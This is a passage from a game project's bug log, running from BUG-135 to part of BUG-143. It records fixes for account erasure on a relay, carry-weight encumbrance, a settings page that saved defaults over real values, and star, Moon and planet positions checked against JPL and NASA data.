  no refusal, so pressing Enter World joins and claims a plot under the erased
  key (src/relay/handlers/home_plots.rs ~97-107 only tells a game that was in
  the world);
- the game's sentence says "reconnect", but no control in the app is called
  that (the way back is Chat > the server's menu > Disconnect, then Connect).

**Fix to make:** when the relay confirms an erase, the app disconnects from that
server and marks it manually disconnected (no auto-reconnect), and the Chat page
shows the plain way back (a Connect button with a sentence saying it signs you
up again). Consider also refusing a game join on the relay for a non-bot key
with no registered name, after confirming no other path leaves an identified key
without one. Web mirror: the same after an erase in the browser.

**Fixed (v0.1449.0):** the relay sends the erasing account's own clients
`account_erased` (with `partial` when any part of the erase failed). The
native app disconnects that server through the shared Disconnect path and
records the erase per identity and server in its config (`account_erased_on`),
so neither the backoff, the boot or unlock auto-connect nor the background links
dial it again; the Chat page's Connect box says connecting signs you up again (an
unfinished erase says to erase again instead); the game's sentence names Chat
and Connect. Web: it stops reconnecting, ends a call in progress, forgets the
saved name (never the key) and shows the note. Not added: refusing a game join
for a key with no registered name, because placeholder names (DesktopUser_NNNN)
are never registered and real players would be refused.

**Known limit, closed by the operator's option 2 (2026-10-04):** only clients
online at the moment of the erase found out, so a second device with the app
closed, a web tab mid-reconnect, or a socket that dropped between the erase and
its receipt signed up again on its next connection. The operator chose, verbatim:
"Let's go with option 2 that way we have a way to cull the list over a period of
time. That way we don't end up with a massive log of all the accounts that erased
themselves after many years or a malicious attack." Now the relay remembers an
erase for a limited time (storage/erased_accounts.rs: a one-way keyed fingerprint
of the key and the day only, kept for `erased_accounts_ttl_days`, default 30, and
never more than `erased_accounts_cap` rows, default 100,000, oldest first; both
editable in Server Settings > ADMIN > Server policy > Erased accounts). A key with
an entry that connects is answered with `account_erased` (`earlier: true`) and is
not signed in at all; a game join from a device still connected from before the
erase is refused with reason `account_erased`; only the person's Connect (native)
or Enter (web) under the erase note sends `sign_up_again`, which forgets the entry
and signs them up again (handlers/sign_ups.rs). The person reads the real number
of days before erasing.

**Review of option 2 (2026-10-04, seventeen findings, two skeptics each).**
Fixed: each entry keeps the window in force when it was made, so raising the
setting later never stretches what a person was told, while lowering it shortens
every entry at once; "for N days" became "for up to N days" and the match is
strict, so N is never exceeded; a row dated in the future (a clock jump) is culled;
the sentence says the backups keep a copy until each is deleted, and the log lines
about erased accounts (including the erase's own) name no key; one expiry pass
(`run_expiry_sweeps`, storage/expiry.rs) runs at start, every six hours and after
every saved settings change; the relay closes a refused identify at once, and the
Tasks page takes `account_erased` as a refusal instead of retrying; a game join
checks the erase again under the world lock, and the name and member row are
written only through a check made in the same step, so an erase landing between
the identify and those writes still wins; a device that was offline is told
whether the erase finished, read from what it left (`erase_left_rows`); the
native in-world sentence for an earlier erase no longer clears itself a frame
later; native asks the server for its settings once the sign-in completes (the
request sent at connect had always been dropped), and says the sentence only when
the server sent its number of days; the fingerprint secret is written atomically,
and a damaged one is reported by `/health` (`erase_memory`) and `just brief`.

What remains: a device that stays offline for longer than the window signs up
again when it next connects, as before (that is the cull the operator chose); the
entry rides into backups until each is deleted, and a "Back up now" copy has no
age limit; if the relay's `data/erased-accounts.key` is lost, old entries stop
matching (and are culled on schedule); a device still connected from before the
erase that ignores `account_erased` can still write chat-side data (a message, a
profile) under the erased key until it disconnects: only its sign-up and its game
join are refused; and desktop apps from v0.1449.0 and older never send
`sign_up_again`, so on a relay with this change an account erased from such an
app can come back from it only after the window (the web is served by the relay
and always matches it). Ship the relay and the desktop app in the same release,
and say this in its notes.

**Second review of option 2 (2026-10-04, eleven findings).** Fixed: the source
test that pins `erase_left_rows` to `delete_account` had its "\r\n" escape
turned into raw line breaks, so on a CRLF checkout (the operator's) it panicked
and `cargo test --lib` went red there while Linux CI stayed green; it now reads
every `del(` call however it is laid out (one also in features.rs, a failure
message only, had the same raw breaks). No log line about an erase names the key
any more, including the game's "left" line and the socket teardown that runs when
the erasing client closes (it names an erased key "an erased account"); the test
now reads those too. The native Server Settings page no longer makes its working
copy from defaults before the server's settings arrive (Save wrote every default
back, and a lowered mailbox or retention window then deleted at once): no form
until they arrive, and a copy with no unsaved edits follows new settings. The
mailbox and retention hints say that saving a lower number deletes older items
at once, for good. Two relays (or tests) creating a key file at once now end with
the same key. `erase_left_rows` reads only what the erase answers for: not a
profile another server gossips back, while a failed delete by name or of listing
images keeps the registration or the listings, so it shows. A link code and the
member row check the erase in the same step, and a refusal on either tells and
closes before anything is bound. The in-world follow reads the erase on the
connected server. The answer to `server_settings_request` (and its role list) goes
to the client that asked, not to everyone; an admin's saved change still goes to
all.

**Not fixed, on purpose: desktop apps from before v0.1449.0.** They do not know
`account_erased`. To such an app, the relay's answer to an erased key is an
unknown message followed by a closed socket; each socket it opens resets its
reconnect backoff (src/lib.rs ~14372) before being closed, so it redials at once,
over and over, until the per-IP identify limit (30 a minute) holds it. Nobody runs
those builds yet, and the project adds no compatibility code before launch (the
no-backwards-compatibility rule in CLAUDE.md), so this is written down instead of
handled: if it is ever seen, the fix is to update the app.

## BUG-136: the carry limit is shown as a fixed 50 kg, and being overloaded does nothing (FIXED v0.1452.0, found 2026-10-04)

**Found by** the Library writer checking the "Force, Levers and Mechanical
Advantage" guide's game tie-in against the code. The inventory system computes
the real limit and an encumbered flag (crates/humanity-systems/src/inventory/mod.rs ~1251-1258:
`weight_capacity + carry_bonus`, where the bonus is the equipped outfit's
`carry_capacity`, e.g. a backpack), but:
- the Inventory page's Weight tile reads its own `max_carry_weight`, a fixed
  50.0 (src/gui/pages/inventory.rs ~38, shown at ~1453), so a backpack never
  shows on it;
- nothing reads `inventory.encumbered` (it is only written and logged), so
  carrying more than the limit has no effect on the player at all.

**Fix to make:** the tile shows the inventory's real limit (capacity plus the
outfit bonus). What being overloaded DOES is a gameplay decision for the
design (the dual-modes rule: a realistic mode and a softened one): slower
walking is the usual answer. Until then, say on the tile that the limit is
advisory.

**Decided (operator, 2026-10-04):** "slower walking in realistic mode and no
jumping in nonzero G based on weight/mass. We can obviously carry heavier in
low-g to zero-g but, mass still applies."

**Fixed (2026-10-04):** the rules live in `crates/humanity-systems/src/encumbrance.rs` and
`src/engine/carry_load.rs` applies them each frame.
- The Weight tile reads the inventory system's own numbers (`GuiState::carry`):
  the pack's 50 kg plus the worn gear's `carry_capacity` (the system now records
  it as `Inventory::carry_bonus_kg`), scaled by the gravity the walk applies
  (9.81 / g: about 2.6 times on Mars, no limit when weightless). A line under
  the tiles says where the limit comes from and why the player is slow. The
  page's own fixed 50 kg, and its weight and volume sums made once on the first
  draw, are gone. `encumbered` uses the same gravity-aware limit.
- Settings > Gameplay > Carrying weight. **Forgiving** (default): a warning on
  the tile and the HUD, no change to movement. **Realistic**: over the limit,
  walking slows by how far over (10% over walks at 90%, never below a 15%
  crawl) and Space does not leave the ground (`CameraController::jump_scale`
  for the homestead, `surface_move::carry_gated_radial` on a planet); and any
  load weighs on the jump's launch speed, sqrt(70 / (70 + load)).
- The slowdown is WALKING only (`CameraController::carry_speed_factor`, and
  `surface_move::carry_walk_factor` on a planet). The first version multiplied
  it into the controller-wide `speed_multiplier`, which on a planet also drives
  dev flight, the flight band and swimming, so an overloaded player in dev
  flight crawled while the HUD said "walking" (caught in review, same day).
- Tests besides the rules: the Weight tile and its note are drawn from
  `GuiState::carry` (`screen_surface` tests), the HUD draws the overload line,
  `carry_load::steer` sets the walk and the jump without touching the effects
  multiplier, and the setting survives a save and a load.
- Left: starting and stopping are instant in both walks (no horizontal
  inertia), and there is no zero-g pushing model, so the jump is the only place
  carried mass acts. Ladders climb at the same rate whatever is carried. The
  mode is each player's own choice, also in the shared world; a server-side
  rule is tracked in `docs/design/in-app-ops.md`.

## BUG-137: the desktop Server Settings page can show defaults, and Save writes them over the real settings (FIXED v0.1450.0, found 2026-10-04)

**Found by** the review of the erase-marker fix round, read from the code. The
desktop app asks for the server's settings in the same moment it identifies
(src/net/ws_client.rs ~222), but the relay ignores everything a socket sends
before it is signed in, so the request is dropped and the app's cached settings
stay empty unless an admin's save happens to broadcast them. The Server Settings
page then seeds its editable copy from DEFAULTS (src/gui/pages/server_settings.rs
~2098-2107: `server_settings.clone().unwrap_or_default()`), shows them as the
server's values, and Save (or the #local checkbox, which sends the whole copy)
writes every default over the real settings: the server name and description,
limits, and windows such as how long DMs are kept, which the expiry pass then
applies.

**Until fixed:** do not press Save in the desktop app's Server Settings.

**Fix in flight (the erase-marker branch's second fix round):** ask for the
settings after sign-in, seed the editable copy only from the real settings and
refresh it when they arrive, keep Save disabled until they have, and answer the
request to the asking client only.

**Fixed** on the erase-marker branch (BUG-135 option 2, its second and final
review rounds). The desktop app asks for the server's settings only once the
sign-in has completed, and again on EVERY newly signed-in socket, whether or
not it already has them (src/gui/connections.rs `socket_signed_in`,
`ask_server_settings_once`); Disconnect, a dropped socket and a server switch
also clear the "asked" mark, so a lost or unreadable answer never leaves the
page waiting for the whole session, and a change another admin saved while
this app was offline is seen after the reconnect. The page waits for the real
settings before it shows a form: until they arrive it says so, and Save, the
Server master row and the feature switches are not there to press
(`page_draft`). When settings arrive, a working copy with no unsaved edits is
refreshed from them (`draft_after_settings_arrive`); one with edits is kept,
and the page says in one line that the server's settings changed while you
were editing, because Save sends the whole copy (`changed_under_edits`). The
relay sends its answer to `server_settings_request` only to the one who asked
(the connections of that key); an admin's saved change still goes to everyone.

## BUG-138: the night sky over Silverdale was black, with a dozen stars and no Milky Way (FIXED v0.1452.0, found 2026-10-04)

**Symptom (found filming the landing page's night-to-sunrise shot):** at 04:00
local over Silverdale, Washington, the sky showed about fifteen points and no
Milky Way. The star pass was being skipped as though it were day.

**Cause:** the daylight gate that skips the star pass when the sun is up
(`engine::ipc::sky_daylight`, v0.1059) compared the frame lock's anchor with the
sun. The anchor is kept in the planet's UNTURNED frame and the sun is in the
world frame, so the gate judged the sun over the wrong longitude by the planet's
whole turn, and the same longitude at every hour: whether it called it day did
not depend on the time at all. At Silverdale on 2026-10-04 it said "day" all
night. Any place could be hit, depending on the date and longitude.

**Fix:** the anchor is turned by the spin the frame lock rides before the sun is
compared with it (`ipc::sun_over_anchor`, shared by the gate and the twilight
fades). Tests: `daylight_gate_tests` (seen red with the unturned anchor) and the
call-site check in `tests/engine_wiring_lint.rs` that both readers pass the live
spin. Vantage `silverdale-night-sky` asks for a full star field at night.

## BUG-139: every night sky was the wrong one: the star catalogue was drawn in its raw axes (FIXED v0.1452.0, found 2026-10-04)

**Symptom (found by the review of the Silverdale clip):** the star points, the
Milky Way glow, the halos and the constellation figures were drawn in the
catalogue's own equatorial axes (north celestial pole along +z), while the
engine's Earth spins about world +Y. So the sky's pole sat on the sky's equator:
Polaris rose and set, and from Silverdale before dawn the south-east showed the
southern Milky Way around Crux and Carina, which never rises at 47.6 degrees
north. The clip's headline, "The real sky over a real place", was false.

**Fix:** a new `renderer/sky_frame.rs` turns the catalogue into the world: the
pole to world +Y, then a turn about the pole that puts the real sun's right
ascension for the date (the Astronomical Almanac's solar formula) on the world
sun. Because the game clock is defined by the sun, that sets the sidereal time
at every place and hour, and the stars stand where they really stand. Both star
pass call sites use it through `ipc::sky_rotation`. Tests: `sky_frame` (Polaris
due north at the latitude at every hour; Sirius, Procyon, Orion, Capella,
Regulus and Deneb within 0.1 degree of the IAU sidereal-time sky over Silverdale
on 2026-10-04; Acrux and Canopus below the horizon; the turn proper, never a
mirror), each seen red against the old identity turn.

**Same change, the stars in daylight:** the renderer has no eye adaptation, so
the star layers kept their night brightness under a dawn sky (the Milky Way
stood in a gold sky with the sun's disc up). `sky_frame::twilight_fades` now
fades the Milky Way first, then the star field, then the brightest stars, as
the DRAWN sky brightens over them, through the star camera's spare `sun_color`
slot in all three sky shaders. The ramps are matched to the drawn sky, not to
the naked-eye limits (`sky_frame::NAKED_EYE`), because the drawn sky is black
through nautical twilight (BUG-141) and the real limits left the frame empty.

**Same change, the pink dome before sunrise:** the sun's corona, a sprite three
times the disc's width, stood up over the horizon before every sunrise and
after every sunset while the ground hid the disc. Glare comes from the disc, so
the disc and the corona are now scaled by how much of the disc is clear of the
planet (`frame_lock::sun_disc_clear`, `sun_disc_tests`, seen red).

**Still not right:** the game has no axial tilt, so the sun sits on the sky's
equator (on 2026-10-04 the real sun is 4.5 degrees south of it), and the planets
and the Moon had the problem in BUG-140 (fixed 2026-10-21).

## BUG-140: the orbit model maps the ecliptic into the world with a reflection (FIXED 2026-10-21, found 2026-10-04)

**Found by reading the code while fixing BUG-139, not yet seen in a picture.**
`cosmos.rs` (`body_position_relative_au`, ~398) maps the ecliptic's x, y, z to
world x, z, y. Swapping two axes is a mirror, not a rotation. Planets therefore
go round the sun from +X toward +Z, which is clockwise seen from world +Y, while
Earth spins counter-clockwise about +Y (`DQuat::from_rotation_y`, east is the
direction of the turn). Real orbits and the real spin turn the same way. The
cosmos page's sub-point maths (`subpoint_lat_lon_deg`, which takes the
equatorial y axis as `P x X`, a proper frame) inherits the same sign problem in
longitude; its tests only check latitude.

**What it would show:** the sun is unaffected on the ground (the spin is defined
from the sun, and BUG-139's sky turn is set from the sun each day). The Moon and
the planets are placed mirror-wise about the sun: by the reasoning above a waxing
Moon would be drawn where a waning one stands, at the matching time of day, and a
planet's place among the stars is off by twice its angle from the sun. Confirm in
a running game against a real ephemeris before fixing.

**Fix to make:** map the ecliptic with a proper rotation (ecliptic y to world -Z),
then follow every reader of the world-frame sun and planets (the spin's sun
azimuth, the home station's phase, BUG-090's `over_its_longitude`, the travel
tool, the hologram, the cosmos page).

**Confirmed, red, 2026-10-21, against real ephemerides** (each test seen failing
on the unfixed code, then passing):

- `cosmos::tests::planets_stand_at_their_jpl_horizons_longitudes`: Mercury to
  Saturn on 2010-06-15, 2026-10-21 and 2040-03-01 against JPL Horizons
  heliocentric vectors (DE441, ecliptic and equinox of J2000, quoted in the
  test), each planet's longitude read in the world by the ground's own east
  (`atan2(-z, x)`, the spin's convention), not through the mapping under test.
  Unfixed: up to 170 degrees out (Mars on 2026-10-21: Horizons 95.1, world
  264.9), latitudes all right. Fixed: 0.32 degree worst (Venus, whose J2000 mean
  anomaly in sol.json sits 0.26 degree off), Earth and Mars within 0.02.
- `cosmos::tests::every_orbit_turns_the_way_the_planet_spins`: unfixed, 204 of
  204 orbit samples turned against the spin; fixed, every prograde orbit is
  counter-clockwise about +Y like the spin, and the six retrograde bodies
  (Phoebe, Triton, Hi'iaka, Namaka, Halley, NEOWISE) the other way.
- `cosmos::tests::the_moon_keeps_the_naval_observatory_phases`: the Moon's
  elongation east of the Sun at twelve phase instants from the US Naval
  Observatory (September to November 2026) and Horizons on the game's date.
  Unfixed, the game drew a FULL Moon at every new Moon and a new Moon at every
  full one, and 47.5 degrees on 2026-10-21 where Horizons gives 115.8. Two
  faults stacked: the mirror, and the Moon having no mean anomaly, node or
  perigee in sol.json (its phase came from a hash of its name, about 170
  degrees out), which nearly cancelled at the quarters and hid both. Fixed: 1.44
  degrees worst, 0.41 on the game's date.
- `dev_travel::tests::the_moon_crosses_the_meridian_at_the_hour_its_phase_says`,
  the same through the ground's chain (spin, then latitude and longitude): a
  first-quarter Moon now stands on the meridian at 18:00, a full one at
  midnight. Unfixed, the new and full Moons were 172 degrees off the meridian.
- `gui::pages::maps::sky_events::tests::subpoints_match_jpl_horizons_in_latitude_and_longitude`
  (`sky_events_tests.rs`): the sub-solar and sub-Mars points on three dates
  against Horizons' apparent RA and Dec less Greenwich sidereal time. Unfixed,
  the June sub-solar point read 179.5 W instead of 0.5 E. Fixed: 0.022 degree
  worst.

**Fix:** `cosmos::world_from_ecliptic` (ecliptic x to world X, ecliptic north to
+Y, ecliptic y to world -Z) and its inverse `ecliptic_from_world`, used by
`body_position_relative_au` and `sample_orbit_points`; the mapping is tested to
be a rotation (`the_ecliptic_enters_the_world_by_a_rotation_never_a_mirror`).
The Moon's node (125.08), perigee (318.15) and mean anomaly (135.27) from JPL
SSD's Planetary Satellite Mean Elements (ecliptic, epoch J2000) and the NASA
fact sheet's sidereal period (27.3217 d) are in sol.json, `catalog_version` 4
so a stale installed copy yields to the shipped one.

**Every reader, and what it needed:**

- The spin's sun azimuth (`frame_lock::sun_azimuth`,
  `dev_travel::planet_spin_from_time`): no change. It now reads the sun's real
  ecliptic longitude instead of minus it, so the planet turns 360.99 degrees a
  solar day in the world frame, as the real Earth does against the stars, and
  the star sky (turned by the sun's azimuth less its right ascension) now holds
  nearly still in the world. Before, the planet turned 359.01 degrees a day in
  the world and the star sky spun the other way, two turns a year, which hid it
  from the ground. The Sun on the ground does not move:
  `the_suns_ground_track_does_not_depend_on_the_ecliptic_mapping` prints the
  sub-solar point at 24 date-hour cells, and the run before the fix and the run
  after are identical.
- The home station's phase and BUG-090's `over_its_longitude`: no change. The
  propagator already turned its plane properly (orbital y to engine -Z); it
  reads the mirror only through the sun's azimuth, which the re-phase adds and
  the spin subtracts, so the home still hangs over -122.3 on every date
  (`a_synchronous_station_hangs_over_its_longitude_on_every_date` passes).
- The star sky (`sky_frame::equatorial_to_world`): no change, it is turned to
  the world sun each frame. Its note and its test helper (`model_sun`) now say
  and use the rotation.
- The travel tool (`dev_travel::teleport_viewpoint`, `ipc` vantages, the lib.rs
  Travel sites) and every other position user (`frame_lock`'s body lock and sun
  occlusion, `ecs::cosmos`, the sky bodies and orbit lines in lib.rs and
  `world_load`): no change; they work in differences within the one world
  frame, so they follow the bodies to their true places.
- The hologram (`renderer::hologram`): no change to the maths, which copies each
  body's world direction; it now turns counter-clockwise seen from above. Its
  comments called `atan2(z, x)` the real longitude, true only under the mirror;
  corrected.
- The Maps page: `subpoint_lat_lon_deg` now reads through
  `cosmos::ecliptic_from_world`, and precesses to the equinox of date (its J2000
  right ascension against sidereal time of date was another 0.37 degree). The
  system view's drawing follows the bodies with no change (a proper look-at
  projection).
- The web Maps page (`web/pages/maps.html`): not a reader. It never used this
  model: its planets sit on circles at golden-angle starting places (a
  placeholder), so it had no BUG-140 to fix and shows no real positions either;
  porting the real model is part of the Maps plan
  (`docs/design/maps-zoom-to-anything.md`).

**Seen in the running game, 2026-10-21 about 11:35 to 11:55 UTC** (probe rig,
the fixed build against the shipped v0.1533.0 as the before, same vantages; the
Moon then 121 degrees east of the Sun, about 76% lit, waxing):

- The Moon from the Earth side, on the Earth-Moon line, 300,000 km out, 10
  degree lens (`camera` body moon at its sub-Earth point, which the vantage
  computes in the engine's own frame): the fixed build draws a waxing gibbous
  lit on the right, the sky's west, toward the Sun; the lit width across the
  middle is 68 px of a 92 px disc, about 74%. v0.1533.0 draws the same Moon lit
  on the LEFT: a waning gibbous, the mirror.
- From the ground over Silverdale (47.645 N, -122.69), local 20:04 with the
  Sun 20.6 degrees down, aimed due south 39.6 degrees up where the fixed model
  says the Moon transits: the fixed build has the Moon there (a disc of the
  Moon's size hiding the orbit lines exactly at the predicted point, but black:
  see below); v0.1533.0 has nothing there, the orbit lines run straight through.
  The stars and the Milky Way stand in the same place in both builds.
- The Maps page (`snapshot_maps_system`, pinned to 2026-09-27 12:00 UTC):
  measured from the Sun on the frame, Saturn 11.5 degrees round from the March
  equinox (real about 11), Jupiter 128 (about 131), Uranus 64 (about 60),
  Neptune 2.3 (about 1 to 2); before, every planet stood mirrored left to right.
  The page's default camera sits BELOW the ecliptic (pitch -69 degrees puts it
  56 AU under), so on that view the orbits now run clockwise: true for a view
  from ecliptic south, but not the view the page's own comment intends
  ("looking down at the ecliptic").

**Still not right, found on the way (the Moon's part FIXED the same day, see
the follow-up below):** the Moon's node and perigee are held at
their J2000 values, while the real node regresses (18.6 years) and the perigee
advances (8.85 years). On 2026-10-21 the real ascending node is at 326.3
degrees, near the held DESCENDING node (305.1), so the drawn Moon can sit up to
about 10 degrees off its real ecliptic latitude, on the wrong side of the
ecliptic for much of the month, and the Maps page's eclipse scan has its
eclipse seasons about three weeks off, drifting further each year. Its phase is
unaffected (within 1.5 degrees for these months). The fix is two published
rates (JPL lists the periods beside the elements) and a mean anomaly that
advances at the anomalistic rate, not the sidereal one. The game's missing axial tilt (BUG-139) still puts a planet up to
23.4 degrees off its real declination among the stars.

**Follow-up, 2026-10-21: the Moon's orbit turns, and the Maps page sees every
solar eclipse (FIXED).** Each check below was seen failing first.

- The data: the Moon's entry in `data/star_systems/sol.json` carries
  `longitude_ascending_node_precession_years: -18.6` and
  `argument_perihelion_precession_years: 5.997` (signed periods: + the angle
  grows, - it shrinks, absent = held), `catalog_version` 5. Any body may carry
  them; nothing in the code names the Moon.
- The model (`crates/humanity-core/src/cosmos.rs`): `orbit_angles_deg_at` turns the node and the
  argument of periapsis at those rates; `mean_anomaly_deg_at` runs the mean
  anomaly at 360 / period less both rates, because the period in the data is
  the sidereal one (the mean longitude's), so the anomaly runs at the
  anomalistic month (27.5546 days) and the phase is unchanged;
  `sample_orbit_points` now takes the moment, so the Moon's orbit line (the
  world's rings, cached at world entry in `engine/world_load.rs`, and the Maps
  page's) is drawn where the orbit lies then.
- The Moon against JPL Horizons
  (`cosmos::tests::the_moon_stands_at_its_jpl_horizons_latitude_and_longitude`,
  fourteen dates 2000 to 2040): held, worst 10.42 degrees in latitude and 14.25
  in longitude, the Moon on the wrong side of the ecliptic on four dates;
  fixed, 0.343 and 2.54. On 2026-10-21 00:00 UT: Horizons latitude -0.408,
  held -1.559, fixed -0.268. A daily sweep 2000 to 2041 (a JavaScript copy of
  the propagator against Horizons' daily vectors) has the same worst days and
  rms errors of 0.135 (latitude) and 1.03 (longitude). The phases stay within
  1.54 degrees of the Naval Observatory's (1.44 before).
- The rates' signs (`the_moons_node_regresses_and_its_perigee_advances`): the
  node -19.355 degrees a year, the perigee +40.675; the model's Moon crosses
  the ecliptic going north in October 2026 at 326.32 (Horizons 327.7).
- Lunar eclipses (`the_moon_meets_earths_shadow_at_nasas_2026_lunar_eclipses`):
  of 2026's thirteen full Moons, the model's Moon meets Earth's umbra at NASA's
  two, 2026-03-03 total (2.9 hours early, 0.343 degree from the shadow's
  centre, total under 0.434) and 2026-08-28 partial (2.6 hours late). Held,
  they fell on 2026-02-01 and 2026-07-29, a month early.
- Solar eclipses on the Maps page
  (`maps::sky_events::tests::the_maps_page_finds_nasas_solar_eclipses_of_2026_and_2027`
  and `the_upcoming_list_names_each_eclipse_at_its_hour`, in
  `sky_events_tests.rs`): NASA has four in 2026 and 2027. Held, the page found
  one, 7.8 hours off and called partial. With the rates it found two, both
  called partial, because the detector asked whether the discs overlap from
  Earth's CENTRE: an eclipse whose shadow falls far from the point under the
  Moon (2026-08-12, gamma 0.90; 2026-02-17, gamma -0.97) never overlaps there.
  `sky_events.rs` now widens the overlap by the Moon's parallax less the Sun's
  (seen from somewhere on Earth), calls an eclipse central when gamma, the
  separation over that parallax, is under 1 (total if the Moon, nearer there by
  sqrt(1 - gamma^2) Earth radii, covers the Sun), and times greatest eclipse by
  the least separation rather than the most coverage. Now all four: 2026-02-17
  partial +2.4 h (NASA: annular, grazing; see below), 2026-08-12 total -1.8 h,
  2027-02-06 annular +1.2 h, 2027-08-02 total -0.0 h, and no others.

**What was read, 2026-10-21** (a reading of public sources):

- JPL Solar System Dynamics, "Planetary Satellite Mean Elements",
  https://ssd.jpl.nasa.gov/sats/elem/ (the server reports it last modified
  2026-10-06). The Moon's row: ephemeris "DE405/LE405", frame "ecliptic", epoch
  "2000-01-01.5", a 384400. km, e 0.0554, w 318.15, M 135.27, i 5.16, node
  125.08, P 27.322 days, P apsis 5.997 years, P node 18.600 years. The page
  defines P as "sidereal period", P apsis as "argument of periapsis precession
  period" and P node as "longitude of the ascending node precession period",
  and warns that the elements "are not intended for ephemeris computation".
  The periods are unsigned. The signs come from Horizons itself: its daily
  geocentric Moon vectors (DE441, ecliptic of J2000, 2000-01-01 to
  2041-01-01, fetched the same day) cross the ecliptic going north 550 times
  with the node moving -19.355 degrees a year (18.600 years, regressing), and
  reach perigee 543 times with it moving +40.671 a year (8.852 years); the
  argument of perigee therefore advances 60.025 a year (5.997 years), JPL's
  figures exactly.
- Kept from the NASA Moon Fact Sheet (nssdc.gsfc.nasa.gov, "Last Updated: 11
  January 2024"): revolution period 27.3217 days, inclination 5.145,
  eccentricity 0.0549. JPL's rounded 27.322 moves the mean longitude 1.4
  degrees by 2026 (longitude worst 4.7 against 2.5 over 2000 to 2040), and its
  e and i measured no better against Horizons.
- NASA eclipse pages by Fred Espenak: "Five Millennium Catalog of Solar
  Eclipses: 2001 to 2100", https://eclipse.gsfc.nasa.gov/SEcat5/SE2001-2100.html
  (page dated 2010 Jul 21), rows "2026 Feb 17 12:13:06 75 ... A ... -0.9743",
  "2026 Aug 12 17:47:06 75 ... T ... 0.8977", "2027 Feb 06 16:00:48 76 ... A
  ... -0.2952", "2027 Aug 02 10:07:50 76 ... T ... 0.1421" (TD of greatest
  eclipse, Delta T, type, gamma); "Decade Tables of Lunar Eclipses: 2021 to
  2030", https://eclipse.gsfc.nasa.gov/LEdecade/LEdecade2021.html (page dated
  2013 Dec 09), "2026 Mar 03 11:34:52 Total" (umbral magnitude 1.151) and
  "2026 Aug 28 04:14:04 Partial" (0.930); and the shadow-size page,
  https://eclipse.gsfc.nasa.gov/LEcat5/shadow.html: "umbral radius: Ru = 1.01 *
  Pm - Ss + Ps" (Danjon's rule, which Espenak's canon uses).

**Still approximate, plainly:** the Moon is a precessing Kepler ellipse with
none of its periodic perturbations (the largest, evection, is over a degree of
longitude, and the real node swings a degree or two either side of its mean
with the Sun, as the crossings above show), so its place is good to 0.35
degree in latitude and 2.5 in longitude, and eclipse times to a few hours (2.9
at worst of the six checked). A grazing eclipse can come out the wrong kind:
NASA's annular of 2026-02-17 (gamma -0.97) is partial on the page, the model's
Moon a few hundredths of a degree too far from the Sun there for its shadow's
axis to touch Earth. The rates are linear, without the
Moon's secular acceleration, fine for decades, not millennia. The Moon's
distance was not checked against Horizons. The Maps page predicts no lunar
eclipses at all (the model would place them right, as the test shows; that is
a feature still to build), and its eclipse readout says whether one is
happening anywhere on Earth, not where you stand. The web Maps page uses none
of this model (see above).

**Also found on the way, and not BUG-140: from the ground at night the Moon is
drawn BLACK (FIXED 2026-10-21 as BUG-212).** The rig frame of 2026-10-21 (below) has the Moon exactly where
the fixed model puts it, but as a black disc you can only see by the orbit lines
it hides. Two camera-local gates switch the Sun off for everything the frame
draws once the Sun is below the observer's horizon, the Moon's own sphere
included: the sun light's colour is multiplied by the atmosphere's
transmittance AT THE CAMERA (`src/lib.rs`, the `sun_transmittance` block before
`set_sun_light`, v0.1004), and the celestial pass's `celestial_sun_day` goes to
0 (BUG-057 #1, v0.1083). Both are right for things in the air beside the camera
and wrong for a body in space, which the Sun lights whatever time it is where
the camera stands. So the night sky never shows a phase, which is exactly when
the Moon is up to be seen. The fix belongs in the frame's light block and the
renderer (a sky body beyond the atmosphere takes the unattenuated sun and a day
factor of 1); it was left to the lighting lane, which owned those files when this
was found.

**Also found on the way, in the Maps page's `system_view.rs`, left to the Maps
lane, which owned it then:** two overlays take world +Z for "ecliptic up",
though +Z lies IN the ecliptic (world +Y is north, before and after this fix).
The Lagrange overlay builds its orbit normal from it, which works out to
`-sign(cos a) * Y` for a body at angle `a` round its parent: it flips every
half orbit, so L4 and L5 trade places for half of each orbit, and it is NaN
when the body sits on the Z axis. The reference-orbit rings are drawn in world
XY, a vertical plane through the poles, not the body's equator.

## BUG-141: the drawn sky stays black through nautical twilight (OPEN, found 2026-10-04)

**Seen filming the Silverdale clip** (the probe rig, operator graphics, stills
looking east at 04:45 to 06:06 local): with the sun 10 degrees below the horizon
the frame over Silverdale is black, sky and ground alike, and still black at
7.6 degrees down; the first orange band shows at about 5 degrees down, and the
sky is lit only in the last 2 or 3. A real sky at 10 degrees down is a deep blue
with an orange band where the sun will rise and a horizon you can see.

**Why, as far as it is known:** the drawn atmosphere is single scattering with a
flat multiple-scatter stand-in (`renderer/atmosphere.rs` says so: "twilight is a
little darker than reality"), and the frame has one fixed exposure, with no eye
adaptation, so a sky ten thousand times dimmer than day draws as black. The
multiple-scattering LUT in `renderer/atmo_luts.rs` is the physics that is
missing, and eye adaptation in the HDR present pass is the other half.

**What depends on it:** the star layers' twilight fades are matched to the
drawn sky (`sky_frame::DRAWN_SKY`) so the stars carry the frame through the
black stretch. When this is fixed, switch them to `sky_frame::NAKED_EYE`, the
real limits (the Milky Way gone 12 degrees down).

## BUG-142: a rig loses a run to EBUSY when its last game is slow to let go of the exe (FIXED v0.1452.0, found 2026-10-04)

**Seen:** `verify-copresence --plots` passed its first join order (60/60) and
then died before the second: `EBUSY: resource busy or locked, copyfile
target\release\HumanityOS.exe -> .probe-rig\copresence\HumanityOS.exe`. The
first order had stopped its game, but Windows keeps the image file locked for
a while after the process is gone, and longer when the game is still letting
go of its GPU resources. The same run had failed this way once before (the
`--entry menu` game-first order, the same day).

**Why:** every rig copied the exe, and on EBUSY waited two seconds
(`ping -n 3`) and tried exactly once more. Four rigs carried the same copy:
probe-sweep, verify-copresence, verify-screens and verify-live-screen.

**Fix:** one shared copy, `scripts/lib/rig-exe-copy.js` `copyExeIntoRig`, used
by all four. It stops anything running from the rig copy, then retries every
500 ms for up to a minute on EBUSY, EPERM or EACCES, stops the rig game again
every ten failed tries (a game that was still starting the first time), says
when it had to wait and how long, and on giving up names the folder that
stayed locked. Any other error is thrown at once. Tests:
`scripts/tests/rig-exe-copy.test.js` (in `just rig-tests`), including a lock
that lasts 4 s, which the old single retry after 2 s could not survive.

## BUG-143: 140 of the vendor's 300 trade goods are not items, so the shop silently never offers them (FIXED v0.1453.0, found 2026-10-04)

**Seen:** the fact check of the Stone, Clay and Earth guide noticed `clay_0` in
`data/trade_goods.ron` with no such item in `data/items.csv` (which calls it
`clay_raw_0`). A count over both files: 140 of the 300 trade-good ids are not
items, among them dirt, bamboo, sulfur, cotton, flax, hemp, lumber, brick, tin
